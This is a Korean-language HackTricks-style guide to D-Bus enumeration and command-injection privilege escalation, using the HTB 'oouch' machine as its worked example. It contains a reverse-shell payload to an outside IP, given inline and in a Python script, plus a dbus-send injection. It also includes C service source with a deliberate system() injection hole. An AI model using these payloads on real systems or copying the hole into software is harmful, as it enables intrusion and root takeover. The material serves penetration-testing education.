# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>D-Bus 열거 및 명령 주입 권한 상승

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**GUI 열거**

D-Bus는 Ubuntu 데스크톱 환경에서 프로세스 간 통신(IPC) 중재자로 사용됩니다. Ubuntu에서는 여러 메시지 버스가 동시에 작동합니다. 시스템 버스는 주로 **권한이 있는 서비스가 시스템 전반에 관련된 서비스를 제공하는 데 사용되며**, 로그인한 사용자마다 세션 버스가 하나씩 있습니다. 세션 버스는 해당 사용자에게만 관련된 서비스를 제공합니다. 권한 상승이 목표이므로, 여기서는 더 높은 권한(예: root)으로 실행되는 서비스와 관련이 있는 시스템 버스에 주로 초점을 맞춥니다. D-Bus 아키텍처에서는 각 세션 버스마다 '라우터'가 있으며, 클라이언트가 통신하려는 서비스를 지정한 주소를 기준으로 클라이언트 메시지를 적절한 서비스로 전달합니다.<sup>[[1]](#references)</sup>

D-Bus의 서비스는 노출하는 **객체**와 **인터페이스**로 정의됩니다. 객체는 일반적인 객체 지향 프로그래밍(OOP) 언어의 클래스 인스턴스에 비유할 수 있으며, 각 인스턴스는 **객체 경로**로 고유하게 식별됩니다. 파일 시스템 경로와 유사한 이 경로는 서비스가 노출하는 각 객체를 고유하게 식별합니다. 연구 목적상 중요한 인터페이스는 **org.freedesktop.DBus.Introspectable** 인터페이스이며, 여기에는 Introspect라는 메서드 하나가 있습니다. 이 메서드는 객체가 지원하는 메서드, 시그널, 속성을 XML 형식으로 반환합니다. 여기서는 속성과 시그널은 제외하고 메서드에 초점을 맞춥니다.

D-Bus 인터페이스와 통신하기 위해 두 가지 도구를 사용했습니다. 스크립트에서 D-Bus가 노출하는 메서드를 쉽게 호출할 수 있는 CLI 도구인 **gdbus**와, [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), 각 버스에서 사용 가능한 서비스를 열거하고 각 서비스에 포함된 객체를 표시하도록 설계된 Python 기반 GUI 도구입니다.

```bash
sudo apt-get install d-feet
```

**세션 버스**를 확인하는 경우 먼저 현재 주소를 확인하세요:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

첫 번째 이미지에는 D-Bus 시스템 버스에 등록된 서비스가 표시되어 있으며, System Bus 버튼을 선택한 후 **org.debin.apt**가 특별히 강조되어 있습니다. 두 번째 이미지에서 볼 수 있듯이, D-Feet은 이 서비스에 객체를 질의하고 선택한 객체의 인터페이스, 메서드, 속성 및 시그널을 표시합니다. 각 메서드의 시그니처도 자세히 표시됩니다.

주목할 만한 기능은 서비스의 **프로세스 ID(pid)** 와 **명령줄**을 표시한다는 점입니다. 이는 서비스가 상승된 권한으로 실행 중인지 확인하는 데 유용하며, 연구의 관련성을 판단하는 데 중요합니다.

**D-Feet에서는 메서드를 호출할 수도 있습니다**: 사용자가 Python 표현식을 매개변수로 입력하면, D-Feet이 이를 D-Bus 형식으로 변환한 후 서비스에 전달합니다.

다만 일부 메서드는 호출을 허용하기 전에 **인증을 요구합니다** . 애초에 목표가 자격 증명 없이 권한을 상승시키는 것이므로 이러한 메서드는 다루지 않겠습니다.

또한 일부 서비스는 org.freedeskto.PolicyKit1이라는 다른 D-Bus 서비스에 사용자가 특정 작업을 수행하도록 허용할지 질의한다는 점에 유의하세요.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**명령줄 열거**

### <span class="translation-source-anchor" id="list-service-objects"></span>서비스 객체 목록

다음 명령으로 열린 D-Bus 인터페이스를 나열할 수 있습니다:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

**`(activatable)`** 으로 표시된 서비스는 특히 주목할 만합니다. **아직 실행 중이 아니지만**, 버스 요청이 들어오면 필요에 따라 시작될 수 있기 때문입니다. `busctl list`에서 멈추지 말고, 해당 이름을 실제로 실행될 바이너리와 연결해 확인하세요.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

이를 통해 활성화 가능한 이름에 대해 어떤 `Exec=` 경로가 시작되는지와 어떤 사용자 권한으로 실행되는지를 빠르게 파악할 수 있습니다. 바이너리 또는 실행 과정의 보호가 취약하면, 비활성 서비스도 여전히 권한 상승 경로가 될 수 있습니다.

권한이 높은 USB 이미징 서비스의 경우, 시스템 버스 이름을 이미지 기록 작업에 적용되는 **실효** 정책과 대조하세요. 레거시 공급업체 규칙은 비밀번호 확인 없이 관리용 Unix 그룹에 `ResultActive=yes`를 허용할 수 있습니다. 현재 계정이 해당 그룹에 속하는지, 세션이 활성 상태인지, 규칙이 실제로 로드되어 다른 규칙에 의해 재정의되지 않았는지, 그리고 설치된 도우미 프로그램이 호출자가 지정한 소스 및 대상 경로를 여전히 허용하는지 확인하세요. 서비스 설명자나 오래된 패키지 버전만으로 임의의 파일에 접근할 수 있다고 단정할 수는 없습니다. 활성화 설명자가 없다고 해서 이미 실행 중인 서비스가 없다는 뜻도 아닙니다. 이미지 기록 메서드를 호출하지 말고 고정된 정책 및 서비스 파일을 살펴보세요. [원본 서비스 분석](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)을 참고하세요.

#### <span class="translation-source-anchor" id="connections"></span>연결

[위키백과에 따르면:](https://en.wikipedia.org/wiki/D-Bus) 프로세스가 버스에 연결을 설정하면, 버스는 해당 연결에 _고유 연결 이름_ 이라는 특별한 버스 이름을 할당합니다. 이 유형의 버스 이름은 변경할 수 없습니다. 연결이 존재하는 한 이름이 바뀌지 않으며, 더 중요한 점은 버스가 유지되는 동안 재사용할 수 없다는 것입니다. 즉, 동일한 프로세스가 버스 연결을 닫았다가 새로 만들더라도 다른 연결에는 해당 고유 연결 이름이 할당되지 않습니다. 고유 연결 이름은 다른 경우에는 사용할 수 없는 콜론 문자로 시작하므로 쉽게 알아볼 수 있습니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>서비스 객체 정보

그런 다음 다음 명령으로 인터페이스에 대한 정보를 얻을 수 있습니다:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

또한 버스 이름을 해당 `systemd` 유닛 및 실행 파일 경로와 대조하세요:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

이를 통해 권한 상승 과정에서 중요한 운영상 질문에 답할 수 있습니다. **메서드 호출이 성공하면 실제 어떤 바이너리와 유닛이 해당 작업을 수행할까요?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>서비스 객체의 인터페이스 나열

충분한 권한이 있어야 합니다.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>서비스 객체의 인터페이스 검사

이 예시에서는 `tree` 매개변수로 검색한 최신 인터페이스를 선택했다는 점에 유의하세요(_이전 섹션 참고_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

관심 대상인 `htb.oouch.Block` 인터페이스의 `.Block` 메서드에 유의하세요. 다른 열의 "s"는 문자열을 입력값으로 기대한다는 의미일 수 있습니다.

위험한 시도를 하기 전에 먼저 **읽기 중심**이거나 그 밖에 위험이 낮은 메서드가 동작하는지 확인하세요. 이렇게 하면 잘못된 구문, 접근 가능하지만 거부되는 경우, 접근 가능하고 허용되는 경우를 명확히 구분할 수 있습니다.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>D-Bus 메서드를 정책 및 작업과 대조하기

인트로스펙션을 통해 **무엇을** 호출할 수 있는지는 알 수 있지만, 호출이 허용되거나 거부되는 **이유**까지 알 수 있는 것은 아닙니다. 실제 권한 상승(privesc) 분류를 위해서는 보통 **세 계층을 함께** 살펴봐야 합니다:

1. 실제로 실행될 바이너리와 유닛을 파악하기 위한 **활성화 메타데이터** (`.service` 파일 또는 `SystemdService=`).
2. 누가 `own`하거나 `send_destination` 또는 `receive_sender`를 할 수 있는지 파악하기 위한 **D-Bus XML 정책** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`).
3. 기본 권한 부여 모델(`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`)을 파악하기 위한 **Polkit 작업 파일** (`/usr/share/polkit-1/actions/*.policy`).

유용한 명령:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

D-Bus 메서드와 Polkit 작업이 1:1로 대응한다고 **가정하지** 마세요. 수정되는 객체나 런타임 컨텍스트에 따라 동일한 메서드가 서로 다른 작업을 선택할 수 있습니다. 따라서 실제로는 다음과 같은 절차를 따릅니다:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose`를 실행하고 관련 `.policy` 파일에서 grep하기
3. `busctl call`, `gdbus call` 또는 `dbusmap --enable-probes --null-agent`를 이용한 저위험 실시간 프로브

프록시 또는 호환성 서비스에는 특히 주의를 기울여야 합니다. 자체적으로 미리 설정한 연결을 통해 다른 D-Bus 서비스로 요청을 전달하는 **root 권한으로 실행되는 프록시**는, 원래 호출자의 신원을 다시 검증하지 않는 한 백엔드가 모든 요청을 UID 0에서 온 것으로 잘못 처리하게 만들 수 있습니다.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>모니터링/캡처 인터페이스

충분한 권한이 있으면(`send_destination` 및 `receive_sender` 권한만으로는 부족함) **D-Bus 통신을 모니터링**할 수 있습니다.

**통신**을 **모니터링**하려면 **root**여야 합니다. root인데도 문제가 계속되면 [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) 및 [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)을 확인하세요.

> [!WARNING]
> D-Bus 설정 파일을 구성해 통신을 **root가 아닌 사용자가 스니핑할 수 있도록** 하는 방법을 알고 있다면 **연락해 주세요**!

모니터링하는 방법:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

다음 예에서는 `htb.oouch.Block` 인터페이스를 모니터링하고 **메시지 "**_**lalalalal**_**"을 잘못된 통신을 통해 전송합니다**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

결과를 Wireshark에서 열 수 있는 **pcapng** 파일로 저장하려면 `monitor` 대신 `capture`를 사용할 수 있습니다:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>불필요한 정보 필터링하기 <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

버스에 정보가 너무 많다면 다음과 같이 일치 규칙을 전달하세요:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

여러 규칙을 지정할 수 있습니다. 메시지가 규칙 중 _하나라도_ 일치하면 출력됩니다. 예를 들면 다음과 같습니다:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

일치 규칙 구문에 대한 자세한 내용은 [D-Bus 문서](http://dbus.freedesktop.org/doc/dbus-specification.html)를 참조하세요.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>더 보기

`busctl`에는 더 많은 옵션이 있습니다. [**여기에서 모두 확인하세요**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**취약한 시나리오**

HTB의 호스트 "oouch"에서 **qtc 사용자**로 실행하면 _/etc/dbus-1/system.d/htb.oouch.Block.conf_ 에 있는 **예상치 못한 D-Bus 설정 파일**을 찾을 수 있습니다:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

이전 설정을 보면 이 D-BUS 통신을 통해 정보를 보내고 받으려면 **`root` 또는 `www-data` 사용자여야 합니다** .

도커 컨테이너 **aeb4525789d8** 안에서 **qtc** 사용자로 실행하면 _/code/oouch/routes.py._ 파일에서 dbus 관련 코드를 찾을 수 있습니다. 다음은 중요한 코드입니다:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

보시다시피 **D-Bus 인터페이스에 연결하고** "client_ip"를 **"Block" 함수**에 전달합니다.

D-Bus 연결의 반대편에서는 C로 컴파일된 바이너리가 실행되고 있습니다. 이 코드는 D-Bus 연결에서 **IP 주소를 수신 대기하고** , **주어진 IP 주소를 차단하기 위해 `system` 함수를 통해 iptables를 호출합니다** .\
**`system` 호출은 명령어 삽입에 취약하도록 의도적으로 작성되었으므로**, 다음과 같은 페이로드를 사용하면 리버스 셸을 생성할 수 있습니다: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>익스플로잇하기

이 페이지의 끝에서 **D-Bus 애플리케이션의 전체 C 코드**를 확인할 수 있습니다. 코드의 91~97행에서 **`D-Bus object path`** 와 **`interface name`** 이 어떻게 **등록되는지** 확인할 수 있습니다. D-Bus 연결로 정보를 보내려면 이 정보가 필요합니다:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

또한 57행을 보면 이 D-Bus 통신에 등록된 **유일한 메서드**의 이름이 `Block`(_**따라서 다음 섹션에서는 페이로드를 서비스 객체 `htb.oouch.Block`, 인터페이스 `/htb/oouch/Block`, 메서드 이름 `Block`으로 전송합니다**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

다음 파이썬 코드는 `Block` 메서드로 페이로드를 전송하기 위해 `block_iface.Block(runme)`을 통해 D-Bus 연결에 메시지를 보냅니다(_이전 코드 조각에서 가져온 코드임에 유의하세요_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl 및 dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send`는 “메시지 버스”로 메시지를 보내는 데 사용하는 도구입니다.
- 메시지 버스 – 애플리케이션 간 통신을 쉽게 해 주는 시스템용 소프트웨어입니다. 메시지가 순서대로 정렬되는 메시지 큐와 관련이 있지만, 메시지 버스에서는 구독 모델에 따라 메시지를 전송하며 속도도 매우 빠릅니다.
- “-system” 태그는 기본적으로 세션 메시지가 아닌 시스템 메시지임을 나타냅니다.
- “–print-reply” 태그는 메시지를 적절한 형식으로 출력하고, 응답이 있으면 사람이 읽을 수 있는 형식으로 표시합니다.
- “–dest=Dbus-Interface-Block”은 Dbus 인터페이스의 주소입니다.
- “–string:”은 인터페이스로 보내려는 메시지의 유형입니다. double, bytes, booleans, int, objpath 등 메시지를 보내는 형식은 여러 가지입니다. 이 가운데 “객체 경로”는 파일 경로를 D-Bus 인터페이스로 전달할 때 유용합니다. 이 경우 특수 파일(FIFO)을 사용해 파일 이름으로 인터페이스에 명령을 전달할 수 있습니다. “string:;” – FIFO 역방향 셸 파일/명령을 지정한 객체 경로를 다시 호출하는 데 사용합니다.

_`htb.oouch.Block.Block`에서 첫 번째 부분(`htb.oouch.Block`)은 서비스 객체를 가리키고, 마지막 부분(`.Block`)은 메서드 이름을 가리킨다는 점에 유의하세요._

### <span class="translation-source-anchor" id="c-code"></span>C 코드

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>자동화된 열거 도구(2023~2025년)

대규모 D-Bus 공격 표면을 `busctl`/`gdbus`로 수동 열거하는 작업은 금방 번거로워집니다. 최근 몇 년 사이 출시된 소규모 FOSS 유틸리티 두 가지를 사용하면 레드팀 또는 CTF 활동을 더 빠르게 진행할 수 있습니다:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap(“D-Bus용 Nmap”)
* 작성자: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* C로 작성됨. 모든 객체 경로를 검색하고 `Introspect` XML을 가져와 해당 경로를 소유한 PID/UID에 매핑하는 단일 정적 바이너리(<50kB)입니다.<sup>[[5]](#references)</sup>
* 유용한 플래그:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* 이 도구는 보호되지 않은 well-known 이름에 `!` 표시를 하여, *장악할 수 있는* (탈취) 서비스나 권한이 없는 셸에서 호출할 수 있는 메서드를 즉시 보여 줍니다.

### uptux.py
* 작성자: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Python만으로 작성된 스크립트로, systemd 유닛의 *쓰기 가능한* 경로 **및** 지나치게 허용적인 D-Bus 정책 파일(예: `send_destination="*"`)을 찾습니다.<sup>[[6]](#references)</sup>
* 빠른 사용법:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* D-Bus 모듈은 아래 디렉터리를 검색하고 일반 사용자가 스푸핑하거나 하이재킹할 수 있는 서비스를 강조 표시합니다:
  * `/etc/dbus-1/system.d/` 및 `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/`(공급업체 재정의)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>주목할 만한 D-Bus 권한 상승 버그(2024~2025년)

최근 공개된 CVE를 살펴보면 사용자 지정 코드에서 유사한 취약 패턴을 찾는 데 도움이 됩니다. 최근의 좋은 사례 두 가지는 다음과 같습니다:<sup>[[2]](#references)[[3]](#references)</sup>

| 연도 | CVE | 구성 요소 | 근본 원인 | 공격 관점의 교훈 |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | 루트 권한으로 실행되는 서비스는 권한이 없는 사용자가 재구성할 수 있는 D-Bus 인터페이스를 노출했으며, 여기에는 공격자가 제어하는 매크로 동작을 불러오는 기능도 포함되었습니다. | 데몬이 시스템 버스에서 **장치/프로필/구성 관리** 기능을 노출한다면, 쓰기 가능한 구성 및 매크로 기능을 단순한 "설정"이 아니라 코드 실행 수단으로 취급하세요. |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | 루트 권한으로 실행되는 호환성 프록시가 원래 호출자의 보안 컨텍스트를 유지하지 않은 채 백엔드 서비스에 요청을 전달해, 백엔드가 프록시를 UID 0으로 신뢰했습니다. | **프록시/브리지/호환성** D-Bus 서비스는 별개의 버그 유형으로 취급하세요. 권한이 필요한 호출을 중계한다면 호출자의 UID/Polkit 컨텍스트가 백엔드에 어떻게 전달되는지 확인하세요. |

주의해서 살펴볼 패턴:
1. 서비스가 **시스템 버스에서 루트 권한으로 실행됩니다**.
2. **권한 확인이 없거나**, 확인 대상이 **잘못된 주체**입니다.
